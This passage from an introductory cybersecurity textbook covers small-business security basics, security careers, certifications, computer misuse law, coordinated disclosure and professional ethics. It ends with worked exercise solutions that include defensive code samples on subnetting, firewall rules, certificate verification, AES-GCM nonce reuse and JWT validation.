| Payments | Written rule that any new payee or changed bank details are confirmed by phone on a known number, and large payments need two people |
| Network | Business-grade router, updated, with separate staff and guest Wi-Fi; no exposed remote desktop |
| People | Short, friendly security training at onboarding and once a year; a culture of reporting, not blame |
| Plan | A one-page incident plan: who to call (IT support, bank, insurer, police, data protection regulator), how to reach each other if email is down, where backups are |
| Suppliers | Know which suppliers hold your data or have access to your systems; check that they use MFA |

Small organisations rarely need specialist tools or staff. They need someone to own the list, the discipline to keep it up, and a trusted IT provider for help. Many governments offer free resources: the UK National Cyber Security Centre’s Small Business Guide, CISA’s resources for small and medium businesses in the US, and equivalents elsewhere.

### 13.9 Worked example: one evening with a family

Sam helps their parents, who are in their seventies, after their father nearly paid a fake parcel fee. In one evening they:

1. install a password manager on both parents’ phones and laptops and move their most important accounts into it, with new unique passwords;
2. set up passkeys for both email accounts and the bank, with a printed recovery sheet kept in a drawer;
3. turn on automatic updates on every device and find that the old tablet no longer receives updates, so it is retired;
4. change the router’s default admin password, update its firmware and move the smart doorbell to the guest network;
5. turn on cloud photo backup with version history;
6. add a PIN to the mobile phone account;
7. agree a family rule: “Any message asking for money, codes or remote access gets a call to Sam first,” with a family code word for real emergencies.

None of it is technical beyond following on-screen instructions, and together these steps defeat almost every attack the parents are likely to face.

### Exercises

1. Write a personal threat model for yourself in five sentences: your most important assets, the most likely threats, and your top three defences.
2. Audit your own email account: what MFA does it use, what recovery options are set, what apps are connected, and are there any forwarding rules you did not create?
3. List four signs that a text message about a delivery is a scam, and what you would do instead of clicking.
4. You receive a call from someone claiming to be your bank’s fraud team, who asks you to read out a code just sent to your phone. Explain what is happening and what to do.
5. Write a one-page incident plan for a five-person charity.
6. Compare the baseline in Section 13.8 with an organisation you know. Which three gaps would you close first, and why?
7. Explain to a non-technical friend, in three sentences, why a password manager makes them safer even though it puts all their passwords in one place.

### Key takeaways

- Start with a personal threat model; priorities differ for different people.
- Password managers, MFA (especially passkeys), a well-secured email account, updates, backups and device encryption stop most attacks.
- Scams share a structure: urgency, unusual payments, requests for codes or access, secrecy. Verify through a channel you choose.
- Secure phones, routers and smart devices; protect privacy because leaked information fuels attacks.
- When hacked, secure email first, recover, enable MFA, and check for persistence such as forwarding rules.
- Small teams can reach a strong baseline with modest cost by following IG1-style essentials and a clear payment verification rule.

## Chapter 14: Careers, certifications, law and ethics

Cybersecurity is a broad profession with room for people who love code, people who love puzzles, people who love policy and people who love explaining things. This final chapter maps the roles, explains how to build skills and credentials, and sets out the legal and ethical framework that every security professional must work within. That framework is not an afterthought: it is what separates a security professional from a criminal using the same knowledge.

### 14.1 The roles

Security work divides into a few families, with many specialisations.

| Role | What the work involves | Good fit if you enjoy |
| --- | --- | --- |
| SOC analyst | Triage alerts, investigate suspicious activity, escalate incidents (Chapter 12) | Pattern-spotting, fast decisions, varied problems |
| Incident responder and digital forensics | Lead investigations, reconstruct timelines, contain and recover; recover evidence from devices and logs | Detective work under pressure |
| Detection engineer and threat hunter | Build and tune detections; hunt for hidden intruders | Data, queries, thinking like an attacker |
| Threat intelligence analyst | Research adversaries and campaigns; turn findings into defensive advice | Research, writing, geopolitics |
| Penetration tester and red teamer | Attack systems with permission to find weaknesses before criminals do | Breaking things, creativity, persistence |
| Security engineer | Design, build and run security controls: identity, endpoint, network, logging | Building systems that work at scale |
| Cloud security engineer | Secure cloud accounts, platforms and infrastructure as code (Chapter 8) | Automation, cloud platforms |
| Application and product security | Threat model designs, review code, run secure development programmes (Chapter 7) | Software development and design |
| Security architect | Design secure systems and set technical direction across an organisation | Big-picture design, trade-offs |
| Governance, risk and compliance (GRC) | Risk assessments, policies, audits, frameworks and regulation (Chapter 11) | Organisation, writing, business thinking |
| Privacy specialist | Data protection programmes, privacy impact assessments, regulatory compliance | Law, ethics, policy |
| Security awareness and culture | Training, phishing simulations, behaviour change | Teaching, communication |
| OT and ICS security | Protect industrial control systems in power, water, manufacturing and transport | Engineering, physical systems |
| AI security | Secure AI systems and use AI in defence; red-team models and agents | Machine learning and security together |
| CISO and security leadership | Lead the programme, manage risk with executives and the board | Strategy, people, influence |

Many people start in a SOC, IT support, system administration, networking or software development and move into security, carrying valuable experience with them. Others come from law, audit, journalism, the military or the sciences. There is no single entry route.

### 14.2 What employers look for

The ISC2 Cybersecurity Workforce Study, published each December from a survey of thousands of professionals and hiring managers, gives a useful picture. Its 2026 edition found that 95% of security teams had at least one skills need, with AI and machine learning the most frequently cited need, and security operations rising sharply to third place. Hiring managers continued to rank non-technical skills, such as problem-solving, judgement and critical thinking, and teamwork, at the top of their priorities, with AI skills close behind ([ISC2 2026 Cybersecurity Workforce Study](https://www.isc2.org/Insights/2026/12/2026-ISC2-Cybersecurity-Workforce-Study)).

In practice, strong candidates for entry-level roles usually show:

- **Fundamentals**: networking (Chapter 3), operating systems including the Linux command line (Chapter 6), how the web works (Chapter 7) and basic cryptography (Chapter 4).
- **Scripting**: enough Python, PowerShell or Bash to automate tasks and parse logs, as in the examples throughout this book.
- **Hands-on evidence**: labs, capture-the-flag write-ups, projects and home-lab notes that show what you can actually do.
- **Communication**: the ability to explain a technical risk clearly to someone who is not technical, in writing and in person. Every role in Section 14.1 depends on it.
- **Curiosity and integrity**: the habit of digging into why something happened, and the trustworthiness that comes with access to sensitive systems.

### 14.3 Building skills

The best way to learn security is to do it, legally. Some proven approaches:

- **Build a home lab** (Appendix C): a few virtual machines on your own computer, including deliberately vulnerable practice systems, where you can attack, defend and break things safely.
- **Play capture-the-flag (CTF) competitions and training platforms.** picoCTF (aimed at students), OverTheWire’s wargames, TryHackMe, Hack The Box and similar platforms provide legal targets with guided paths from beginner to advanced, for both offence and defence.
- **Work through deliberately vulnerable applications** such as OWASP Juice Shop to practise web security (Chapter 7) on software designed to be attacked.
- **Build defensive projects**: set up a SIEM in your lab, write detections, threat model an app you use, harden a server against a CIS Benchmark.
- **Read and write**: follow incident reports, vendor research and government advisories; write up what you learn in a blog or portfolio. Teaching something is the fastest way to discover what you do not understand.
- **Join the community**: local OWASP chapters, BSides conferences, university societies and online communities welcome newcomers and are where many people find mentors and jobs.
- **Contribute to open source**: documentation, detection rules, tools. It is public evidence of skill and a way to give back.

### 14.4 Certifications

Certifications are not a substitute for skill, but they give structure to learning, help applications pass screening, and are required for some roles, especially in government and defence. A sensible path moves from broad foundations to specialisation.

| Level | Certification | Body | Notes |
| --- | --- | --- | --- |
| Entry | Certified in Cybersecurity (CC) | ISC2 | Foundational concepts; no experience required |
| Entry | Security+ | CompTIA | The most widely recognised entry-level certification; version 8 (SY0-801) launched in November 2026, with the previous version retiring in June 2027 |
| Entry | Google Cybersecurity Certificate and similar course-based certificates | Various | Structured introductory programmes with hands-on labs |
| Intermediate | CySA+, PenTest+ | CompTIA | Security analysis and penetration testing |
| Intermediate | GSEC, GCIH and other GIAC certifications | GIAC (associated with SANS training) | Respected, practical, but expensive |
| Intermediate | Cloud security certifications from AWS, Microsoft and Google | Cloud providers | Valuable for cloud roles |
| Advanced | OSCP | OffSec | A demanding hands-on penetration testing exam |
| Advanced | CISSP | ISC2 | Broad management-level certification; requires five years’ experience across its domains (one year can be waived) |
| Advanced | CISM, CISA | ISACA | Security management, and IT audit |
| Advanced | CCSP | ISC2 | Cloud security, at a level similar to CISSP |

([CompTIA Security+](https://www.comptia.org/en-us/certifications/security/)). Certification details, prices and requirements change, so check each body’s current information. A good rule is to choose certifications for the job you want next, not the one after, and to pair each with hands-on practice so that the credential reflects real ability.

### 14.5 The law

This section gives a general orientation, not legal advice; laws differ between countries and change over time.

**Computer misuse laws.** Almost every country criminalises unauthorised access to computer systems. In the United States, the **Computer Fraud and Abuse Act (CFAA)** of 1986 is the main federal law; in the UK, the **Computer Misuse Act 1990**; in the EU, Directive 2013/40/EU on attacks against information systems sets common standards; and the Council of Europe’s **Budapest Convention** on Cybercrime (2001) coordinates laws and cooperation among dozens of countries. These laws typically cover accessing a system without authorisation, exceeding authorised access, modifying or damaging data, and making or supplying tools for these offences. Intent matters in some offences, but not all: “I was only looking” or “I was trying to help” is not a defence to unauthorised access.

**Authorisation is everything.** The difference between a penetration test and a crime is permission. Professional testing is governed by:

- a **written authorisation** from someone with the authority to grant it, for the specific systems involved (an employee cannot authorise testing of a cloud provider’s infrastructure, and a customer cannot authorise testing of a shared hosting platform);
- a **scope** listing exactly which systems, addresses and applications may be tested, and which may not;
- **rules of engagement** covering dates and times, allowed techniques, how to handle sensitive data found, and who to contact if something breaks or a real intruder is discovered.

Attitudes to good-faith research have softened somewhat: in 2022 the US Department of Justice announced that it would not prosecute good-faith security research under the CFAA, and several countries have discussed reforms to protect researchers. These policies are narrow and are not a licence to test systems without permission. When in doubt, don’t.

**Other relevant law** includes data protection law (Section 11.6), which applies to personal data you encounter during testing or investigations; laws on intercepting communications, which can apply to monitoring network traffic; employment law on monitoring staff; and export controls, which apply to some security tools and cryptography.

### 14.6 Coordinated vulnerability disclosure

What should you do if you find a vulnerability in someone else’s software or service? The accepted approach is **coordinated vulnerability disclosure (CVD)**: report it privately to the vendor or owner, give them reasonable time to fix it (90 days is a common default, adjusted by agreement), and publish details only after a fix is available or the deadline passes, ideally in coordination with them.

The infrastructure for this has matured:

- Many organisations publish a **vulnerability disclosure policy** describing how to report issues and promising not to pursue good-faith researchers who follow it. A `security.txt` file at `/.well-known/security.txt` on a website (RFC 9116) tells researchers where to send reports.
- **Bug bounty programmes**, run directly or through platforms such as HackerOne and Bugcrowd, pay researchers for valid findings within a published scope.
- **CVE Numbering Authorities** assign CVE identifiers (Section 6.6) so that vulnerabilities can be tracked consistently.
- National bodies such as CISA and the UK’s NCSC can help coordinate when a vendor is unresponsive.
- International standards ISO/IEC 29147 and 30111 describe how vendors should receive and handle reports.

If you find a vulnerability by accident, for instance while using a website normally, stop, do not access more data than you already saw, do not keep copies of personal data, and report it through the organisation’s published channel. If there is no channel and you are unsure, seek advice before acting.

### 14.7 Ethics

Security professionals are trusted with access to systems, data and secrets that others cannot see. That trust is the profession’s foundation, and professional bodies codify it. The ISC2 Code of Ethics, for example, has four canons: protect society, the common good, necessary public trust and confidence, and the infrastructure; act honourably, honestly, justly, responsibly and legally; provide diligent and competent service to principals; and advance and protect the profession. ACM, ISACA and other bodies have similar codes.

Ethical questions arise constantly in practice:

- **Privacy.** You may be able to read colleagues’ email in an investigation. Access only what the investigation requires, and handle it with discretion.
- **Dual use.** Tools and knowledge that defend can also attack. Share responsibly, and think about who benefits from what you publish.
- **Honesty about risk.** Neither exaggerate threats to win budget nor play them down to please leaders. Report findings accurately, including your own mistakes.
- **Conflicts of interest.** Recommending a product you have a stake in, or testing a system you designed, needs disclosure.
- **Pressure to cut corners.** Being asked to sign off a risk you believe is unacceptable, or to hide a breach, are moments when the profession’s codes, the law and, where necessary, whistleblowing protections matter.
- **Offensive work.** Even authorised attacks can cause harm: a test that takes down a hospital system or exposes customer data. Care, scope discipline and clear communication are ethical obligations, not just professional ones.

A simple test helps: would you be comfortable explaining what you did, and why, to the people whose systems and data were affected?

### 14.8 Where the field is heading

Several trends will shape security careers over the next decade, and they run through this book:

- **AI on both sides** (Sections 1.7 and 10.11): faster attacks and faster defence, new attack surfaces in AI systems and agents, and changing roles as routine analysis is automated. Professionals who understand both AI and security are in especially high demand.
- **Identity as the perimeter** (Chapter 5): passkeys replacing passwords, and the growing challenge of non-human identities.
- **Post-quantum migration** (Section 4.12): a long, organisation-wide upgrade of cryptography.
- **Regulation and accountability** (Section 11.6): secure-by-design obligations on software makers, incident reporting duties and personal accountability for leaders, creating demand for GRC skills.
- **Operational technology**: as factories, grids and vehicles connect, the line between cyber and physical safety blurs.
- **Fundamentals still win**: whatever the technology, most breaches still come from unpatched systems, phished people and stolen credentials. Doing the basics well remains the most valuable skill of all.

### 14.9 Worked example: a twelve-month plan into the field

Priya works in IT support and wants to become a SOC analyst. A realistic plan:

| Months | Focus | Evidence produced |
| --- | --- | --- |
| 1 to 2 | Fundamentals: work through this book; refresh networking and Linux; learn enough Python to parse logs | Exercise solutions and small scripts on a public code repository |
| 3 to 4 | Build a home lab (Appendix C) with a Windows machine, a Linux server and a free SIEM; collect logs | Lab write-up with diagrams |
| 4 to 5 | Study for and pass an entry-level certification such as Security+ | Certification |
| 5 to 8 | Defensive practice: blue-team rooms on training platforms, write detections for attacks run in the lab, map them to ATT&CK | Blog posts explaining three detections |
| 6 to 9 | Volunteer for security tasks at work: patch reporting, phishing-report triage, access reviews | Real-world experience on the CV |
| 9 to 12 | Join a local security meet-up, enter a beginner CTF as part of a team, and apply for SOC roles, using the portfolio in interviews | Network, references, applications |

By the end, Priya can show rather than tell. In interviews she walks through a detection she wrote, explains why it fires, how she tuned it and what she would do when it alerts. That is the kind of evidence hiring managers remember.

### Exercises

1. Choose two roles from Section 14.1 that interest you. For each, list three skills from this book that the role uses and one you would need to develop.
2. Find a job advertisement for an entry-level security role and map each requirement to a chapter of this book or to a gap in your skills.
3. Explain why written authorisation from the right person is essential before any security test, and give an example where an employee could not legally authorise a test.
4. You notice that changing a number in a website’s URL shows another customer’s order. Describe exactly what you should and should not do next.
5. Look up an organisation’s `security.txt` file (for example, at a large technology company’s website) and summarise what it tells a researcher.
6. Discuss an ethical dilemma from Section 14.7 with a friend or classmate, and write down the arguments on each side and what you would do.
7. Write your own twelve-month plan, in the style of Section 14.9, for the role you want.

### Key takeaways

- Security offers many roles across operations, engineering, offence, governance and leadership; people enter from many backgrounds.
- Employers value fundamentals, scripting, hands-on evidence, communication and integrity; build them through labs, CTFs, projects and community.
- Certifications give structure and open doors; pair them with practice and choose them for your next role.
- Computer misuse laws make unauthorised access a crime; authorisation, scope and rules of engagement define legitimate testing.
- Report vulnerabilities through coordinated disclosure, and follow a professional code of ethics.
- AI, identity, post-quantum cryptography and regulation will shape the field, but fundamentals will keep stopping most attacks.

## Appendix A: Solutions to the exercises

These are worked solutions. For open-ended questions, the answer shows one good response and the reasoning a marker would look for; yours may differ and still be right. Every program in this appendix was run on 23 December 2026 in the environment described in the preface, and the outputs shown are from that run.

### Chapter 1

**1.** (a) Vulnerability: the flawed browser version is a weakness. (b) Threat: a group with a motive to cause harm. (c) Control: the update removes the vulnerability. (d) Asset: the data of value. (e) Exploit: the technique that takes advantage of the vulnerability.

**2.** A security incident is any event that harms or threatens confidentiality, integrity or availability; a data breach is an incident where data is confirmed to have been exposed to an unauthorised party. A denial-of-service attack that takes a website offline for an hour is an incident but not a breach, because no data was exposed. So is ransomware that encrypts files without stealing them, or a malware infection caught and removed before it accessed anything.

**3.** Example answers. **WannaCry**: launched by a state-linked group (it has been attributed to North Korea) though it behaved like criminal ransomware; applying the March 2017 patch, or blocking SMB from untrusted networks, would have prevented infection. **Colonial Pipeline**: an organised ransomware group; multi-factor authentication on the VPN, or removing the unused account, would have blocked the entry point. **SolarWinds**: a nation-state group; hardening and monitoring the build pipeline, and limiting what the monitoring software could reach on customer networks, would have limited it. Any well-justified pairing earns full marks.

**4.** “Most attacks are not aimed at you personally; criminals run automated tools that scan the whole internet and send phishing to millions of addresses, then exploit whoever is vulnerable. Small businesses are attractive precisely because they often lack basic defences, and their money, customer data and email accounts are worth stealing. A few simple steps, such as MFA, updates and backups, stop most of these attacks.”

**5.** Digital: the school website, the learning platform, student information system, staff and student email, Wi-Fi network, cloud file storage, remote-access tools, payment system for meals and trips, CCTV system. Human: teachers, administrative staff (especially those handling payments), students, parents, IT contractors. Physical: offices and server cupboards, staff laptops taken home, classroom computers, USB ports, printers holding documents, paper records.

**6.** Possible reasons: attackers increasingly use automated and AI-assisted tools to find and exploit vulnerabilities quickly, especially in internet-facing edge devices; and wider use of MFA and passkeys has made stolen credentials less useful, pushing attackers towards exploitation. Caution: one year’s figure reflects the incidents contributed to that year’s dataset and how they were classified; methodology and sample changes can move percentages, so look for trends across several years and corroborating sources before drawing firm conclusions.

**7.** Assets: patient records and appointment data (high confidentiality, also availability), the booking website, email, payment details, staff devices, reputation. Threats: phishing criminals, ransomware affiliates, payment fraudsters, a careless or disgruntled insider. Vulnerabilities to look for: shared logins on the practice-management system, no MFA, unpatched reception PCs, no tested backups, no payment verification. Risks: account takeover exposing patient data and regulatory fines; ransomware halting appointments; invoice fraud. Most important single control: MFA on email and the practice-management system, because account takeover is the most likely route to the most damaging outcome. (A strong case can also be made for backups if the records are stored locally.)

### Chapter 2

**1.** (a) Integrity: the grade was changed without authorisation. (b) Availability. (c) Confidentiality: the data is exposed; integrity and availability of the company’s own copy are unaffected if it was backed up. (d) Availability (files encrypted) and confidentiality (data leaked): double extortion attacks both.

**2.** Hospital records: availability first (clinicians need records in emergencies), then integrity (a wrong allergy or dose is dangerous), then confidentiality (very important, but a breach is less immediately life-threatening than missing or wrong data). Train timetable: integrity first (wrong times mislead thousands), availability second, confidentiality last (the data is public).

**3.** Authorisation is missing: the application authenticates the user but never checks that the requested invoice belongs to them. An attacker can change the number in the URL and read other customers’ invoices, an insecure direct object reference (Section 7.3).

**4.** Least privilege: a hotel key card opens only your room, and only during your stay. Separation of privilege: a bank safe-deposit box needs both the customer’s key and the bank’s key. Fail-safe defaults: an electronic door lock that stays locked during a power cut (for security doors; fire exits are deliberately the opposite, showing that safety and security sometimes conflict). Defence in depth: a home with a locked gate, a locked door, an alarm and a safe for valuables.

**5.** (a) Detective, administrative. (b) Preventive, technical (it can also be seen as limiting impact). (c) Preventive, physical. (d) Corrective, technical. (e) Deterrent, physical.

**6.** In a flat network protected only at the perimeter, anything inside is trusted, so an attacker who phishes one laptop can usually reach every server and move freely. Zero trust removes trust based on network location: every request to every resource is authenticated and authorised using the user’s identity, device health and context, access is granted per application with least privilege, and activity is monitored, so one compromised device yields little.

**7.** Elements: user and mobile app (external entity and process on the user’s device), API back end (process), cloud object storage (data store), user database (data store), other users viewing photos (external entities). Trust boundaries: between the device and the API (internet), between the API and cloud storage, and between stored photos and the users who view them. Threats: **S**poofing: an attacker uses a stolen session token to upload as someone else; mitigate with secure sessions and MFA. **T**ampering: a user overwrites another user’s photo by guessing its storage path; mitigate with server-side ownership checks and random object names. **R**epudiation: a user denies uploading an offensive image; mitigate with upload logs. **I**nformation disclosure: the storage bucket is public and photos marked private are viewable, or photo metadata leaks GPS location; mitigate with private buckets, signed URLs and stripping metadata. **D**enial of service: huge uploads exhaust storage; mitigate with size limits and rate limits. **E**levation of privilege: a crafted image exploits a vulnerable image-processing library on the server; mitigate with updated libraries, sandboxed processing and type checking.

### Chapter 3

**1.** (a) Layer 2, data link. (b) Layer 3, network. (c) Layer 7, application. (d) Layer 4, transport. (e) Layer 2 (ARP maps layer 3 addresses to layer 2 addresses, so it is often described as working between them).

**2.** A /22 has 1,024 addresses; eight equal subnets are /25 each (128 addresses, 126 usable hosts).

```python
import ipaddress
for sub in ipaddress.ip_network("10.20.0.0/22").subnets(new_prefix=25):
    hosts = list(sub.hosts())
    print(f"{str(sub):16} {hosts[0]} - {hosts[-1]}")
```

Output:

```text
10.20.0.0/25     10.20.0.1 - 10.20.0.126
10.20.0.128/25   10.20.0.129 - 10.20.0.254
10.20.1.0/25     10.20.1.1 - 10.20.1.126
10.20.1.128/25   10.20.1.129 - 10.20.1.254
10.20.2.0/25     10.20.2.1 - 10.20.2.126
10.20.2.128/25   10.20.2.129 - 10.20.2.254
10.20.3.0/25     10.20.3.1 - 10.20.3.126
10.20.3.128/25   10.20.3.129 - 10.20.3.254
```

**3.** 22: SSH. Acceptable only if needed, key-only, and ideally restricted to known addresses or replaced by a managed access service. 443: HTTPS, expected for a public website. 3389: Windows Remote Desktop; it should not be exposed to the internet, as it is a leading ransomware entry point; put it behind a VPN or ZTNA. 6379: Redis, a database cache that often runs without authentication; it must never be internet-facing.

**4.** A closed port means the host replied with a TCP RST: it is reachable but nothing is listening. A filtered port means no reply came back (or an ICMP unreachable message), usually because a firewall silently dropped the probe, so the scanner cannot tell whether a service is there.

**5.** UDP has no handshake, so a server replies to whatever source address a packet claims, and an attacker can forge the victim’s address. If the reply is much larger than the request, the attacker’s traffic is multiplied towards the victim. TCP requires a three-way handshake before data flows, so a forged source address never completes the connection, and only small SYN-ACK packets are sent to the victim.

**6.** The attacker on the same local network sends forged ARP replies saying the router’s IP address belongs to the attacker’s MAC address (and may tell the router the victim’s IP belongs to them too). Devices update their ARP caches and send traffic to the attacker, who forwards it on, sitting in the middle. HTTPS still protects the password because it is encrypted with keys agreed through TLS, and the attacker cannot impersonate the real site without a valid certificate for its name; the browser would show a certificate error.

**7.** Add one line after the SSH rule in the input chain:

```text
        ip saddr 192.168.10.64/26 tcp dport 5432 accept    # PostgreSQL from the servers subnet
```

With the modified file saved as `fw2.nft`, `nft -c -f fw2.nft && echo "syntax OK"` printed `syntax OK`. Because the default policy is drop, PostgreSQL remains closed to every other address.

**8.** Three VLANs or SSIDs: a guest Wi-Fi network with client isolation and internet-only access; a payments network for card terminals, reachable only to the payment processor; and a staff network for the tablet with access to the business systems it needs. Use WPA3 (or WPA2 with a long passphrase) for staff and payments networks, WPA3 Enhanced Open or a separate passphrase for guests, change router defaults, keep firmware updated, and never print the staff passphrase on the counter.

### Chapter 4

**1.** Hashing produces a fixed-size, one-way fingerprint with no key; use it to check file integrity or, with a slow salted function, to store passwords. Encryption transforms data with a key so only key holders can reverse it; use it to protect data in transit (TLS) or at rest (disk encryption). Encoding changes data’s representation with no secret at all and anyone can reverse it; use it to carry binary data in text formats, as Base64 does in email attachments and JWTs. Only encryption provides confidentiality.

**2.** SHA-256 being unbroken is irrelevant: attackers do not reverse it, they guess passwords and hash each guess. SHA-256 is designed to be fast, so a stolen database can be attacked at billions of guesses per second, and without a salt identical passwords share hashes and precomputed tables work. Use a slow, salted, memory-hard password hashing function such as Argon2id (or scrypt, bcrypt, or PBKDF2 with a high iteration count), through a maintained library.

**3.** With `PasswordHasher(time_cost=6, memory_cost=131072)`, one hash took 293 ms on the test machine (compared with 69 ms for the defaults) and the stored hash records `m=131072,t=6,p=4`. Higher cost makes offline guessing about four times more expensive per guess and uses 128 MiB per hash. For a busy site, each login costs that CPU time and memory, so many simultaneous logins could exhaust the server or become a denial-of-service risk. The usual approach is to pick the highest settings that keep login latency acceptable (OWASP suggests targets) on the production hardware, and to rate-limit login attempts.

**4.** The shop must recompute the HMAC of the exact raw request body with the shared secret and the algorithm the processor documents, compare it with the tag in the request header using a constant-time comparison, reject it if it does not match, and also check a timestamp or unique ID to stop an attacker replaying an old genuine message. Only then should it trust the “paid” status, ideally by also confirming the payment with the processor’s API. The comparison must be constant-time because an ordinary comparison returns faster when early characters differ, letting an attacker recover a valid tag character by character from timing.

**5.** This program shows both:

```python
import os
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.exceptions import InvalidTag
k1, k2 = AESGCM.generate_key(bit_length=256), AESGCM.generate_key(bit_length=256)
nonce = os.urandom(12)
ct = AESGCM(k1).encrypt(nonce, b"secret recipe", None)
try:
    AESGCM(k2).decrypt(nonce, ct, None)
except InvalidTag:
    print("wrong key: InvalidTag")
# Nonce reuse: XOR of two ciphertexts equals XOR of the two plaintexts
p1, p2 = b"PAY ROSA 100 GBP", b"PAY EVE 9999 GBP"
c1 = AESGCM(k1).encrypt(nonce, p1, None)[:16]
c2 = AESGCM(k1).encrypt(nonce, p2, None)[:16]
x = bytes(a ^ b for a, b in zip(c1, c2))
print("c1 XOR c2 == p1 XOR p2:", x == bytes(a ^ b for a, b in zip(p1, p2)))
print("recovered p2 from p1:", bytes(a ^ b for a, b in zip(x, p1)).decode())
```

Output:

```text
wrong key: InvalidTag
c1 XOR c2 == p1 XOR p2: True
recovered p2 from p1: PAY EVE 9999 GBP
```

Decryption still “works” with a reused nonce, which is what makes the mistake dangerous: nothing fails visibly. GCM encrypts by XORing the plaintext with a keystream derived from the key and nonce, so the same nonce gives the same keystream. XORing two ciphertexts cancels it, and anyone who knows or guesses one plaintext recovers the other, as the last line shows. Nonce reuse also lets an attacker recover the authentication key and forge messages.

**6.** Alice generates a random symmetric key and encrypts the file with AES-GCM (fast bulk encryption). She encrypts that symmetric key with Bob’s public key (or derives a shared key with Bob’s public key through key agreement), so only Bob’s private key can recover it. She signs the file, or a hash of it, with her own private key. Bob uses his private key to recover the symmetric key, decrypts the file, and verifies the signature with Alice’s public key. Both public keys must be authentic, for example via certificates or verified fingerprints.

**7.** Using the lab CA from Section 4.8:

```console
$ openssl req -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes -keyout api.key -out api.csr -subj "/CN=api.bakery.test"
$ printf "subjectAltName=DNS:api.bakery.test\nextendedKeyUsage=serverAuth\n" > api.cnf
$ openssl x509 -req -in api.csr -CA ca.crt -CAkey ca.key -CAcreateserial -out api.crt -days 30 -extfile api.cnf
$ openssl verify -CAfile ca.crt api.crt
api.crt: OK
$ openssl req -x509 -newkey ed25519 -nodes -keyout rogue.key -out rogue.crt -days 30 -subj "/CN=Rogue CA"
$ openssl verify -CAfile rogue.crt api.crt
error 20 at 0 depth lookup: unable to get local issuer certificate
error api.crt: verification failed
```

`openssl x509 -in api.crt -noout -dates` showed a 30-day validity period (23 December 2026 to 22 January 2027). The certificate verifies only against the CA that signed it.

**8.** (1) Chain to a trusted root with valid signatures: stops an attacker presenting a self-made certificate. (2) Name matches the Subject Alternative Name: stops an attacker using a valid certificate for their own domain to impersonate yours. (3) Within validity dates: limits the use of old certificates whose keys may have leaked. (4) Not revoked: stops use of certificates known to be compromised or misissued. (5) Correct purpose (server authentication): stops, for example, an email-signing certificate being used to impersonate a website.

**9.** TLS 1.3 derives session keys from temporary (ephemeral) key-agreement keys generated fresh for each connection and discarded afterwards; the server’s long-term private key is used only to sign the handshake, proving identity. An attacker who later steals the long-term key can impersonate the server in future, but cannot decrypt previously recorded sessions, because the ephemeral keys that protected them no longer exist.

**10.** An adversary recording the traffic today could decrypt it once a large quantum computer can break RSA, and medical records must stay confidential for decades, so the threat is already real. Actions: move connections to hybrid post-quantum key exchange (X25519 with ML-KEM) where supported, and inventory systems handling long-lived sensitive data to prioritise their migration and require post-quantum plans from vendors. Reducing the amount of sensitive data sent over the network at all also helps.

### Chapter 5

**1.** Joiner: a new hire’s account is created by copying a colleague’s, inheriting access to payroll they should never see; an incident could be accidental exposure of salaries. Mover: an engineer moves to sales but keeps production database access; if their laptop is compromised, the attacker reaches production. Leaver: a contractor’s cloud account is not disabled; months later they, or someone who stole their credentials, copy customer data.

**2.** (a) Know plus know: not MFA. (b) The password is know; unlocking the passkey with a fingerprint on a phone combines have (the phone holding the private key) and are (the fingerprint), so this is MFA, and strong. (c) Have plus know: MFA. (d) Know plus have (the phone receiving the SMS): technically MFA, but the weakest form because of SIM swapping and phishing.

**3.** Twenty random printable characters give 20 × log2(94), about 131.1 bits. Each diceware word gives log2(7776), about 12.9 bits, so 11 words (about 142 bits) are needed to match or exceed it; 10 words give about 129 bits, just short. The program’s figures assume every character or word is chosen uniformly at random. A person inventing a password follows predictable patterns (words, names, dates, keyboard runs, substitutions like @ for a), and cracking tools try those first, so a human-chosen password has far less entropy than its length suggests.

**4.** Research and real breach data showed that forced changes lead people to make small predictable edits (`Spring2026!` to `Summer2026!`) and to write passwords down, while composition rules produce predictable patterns (a capital first letter, a digit and a symbol at the end) without adding much real unpredictability. Both add user burden without improving security. NIST now emphasises length, blocking known-bad passwords, allowing password managers, and changing passwords only when there is evidence of compromise.

**5.** Call `totp(key)` with no `at` argument to use the current time; an authenticator app given the secret `JBSWY3DPEHPK3PXP` shows the same six digits during the same 30-second window. (The result changes every 30 seconds, so no fixed output is shown here.) The clock must be accurate because both sides compute the code from the current time step; if the phone’s clock drifts by more than the server’s tolerance (usually one step either side), the codes will not match.

**6.** The victim clicks a link to a look-alike domain that proxies the real site. They type their password; the kit forwards it to the real site, which asks for a TOTP code; the kit shows the same prompt, the victim types the code, and the kit relays it within the 30-second window. The real site issues a session cookie, which the kit captures, so the attacker is now logged in as the victim. With a passkey, the browser tells the authenticator the origin of the page asking (the look-alike domain), and the authenticator has no key for that origin, so it signs nothing. Even if a signature were relayed, it is bound to the wrong origin and the real site would reject it.

**7.** This extension reuses the helper functions from `jwt_demo.py`:

```python
import time, json, hmac, hashlib, base64
exec(open("../ch5/jwt_demo.py").read().split("token = make_token")[0])   # reuse helpers

def check_token_full(token, now=None, issuer="bakery-auth"):
    claims = check_token(token)                       # signature and algorithm first
    now = time.time() if now is None else now
    if "exp" not in claims or now >= claims["exp"]:
        raise ValueError("token expired")
    if claims.get("iss") != issuer:
        raise ValueError("wrong issuer")
    return claims

good = make_token({"sub": "rosa", "iss": "bakery-auth", "exp": 1798020000})
print(check_token_full(good, now=1798010000))
for label, tok, now in [("expired", good, 1798030000),
                        ("wrong iss", make_token({"sub": "rosa", "iss": "evil", "exp": 1798020000}), 1798010000)]:
    try:
        check_token_full(tok, now=now)
    except ValueError as e:
        print(label, "->", e)
```

Output:

```text
{'sub': 'rosa', 'iss': 'bakery-auth', 'exp': 1798020000}
expired -> token expired
wrong iss -> wrong issuer
```

The signature is checked first, so the claims are trusted only once they are known to be genuine. Passing `now` explicitly makes the checks testable.

**8.** Attribute-based access control fits best: the rule combines user attributes (role nurse, assigned ward), resource attributes (patient’s ward), and context (on shift now, hospital-managed device). Plain RBAC grants permissions per role, so it would need a separate role for every ward and every shift pattern, an explosion of roles that still cannot express time or device conditions.

**9.** Separate admin accounts blunt phishing of the everyday account. Just-in-time access blunts theft of standing privileged credentials, because they mostly do not exist. Credential vaulting with rotation blunts reuse of leaked shared or service passwords. Unique local administrator passwords (LAPS) blunt lateral movement with one stolen local admin password. Session monitoring and alerts on break-glass use blunt quiet abuse of privileged access.

### Chapter 6

**1.** (a) 600. (b) 750. (c) 444. A file containing an API key should be 600 (or 400), readable only by the account that needs it, and ideally the key should be in a secrets manager rather than a file.

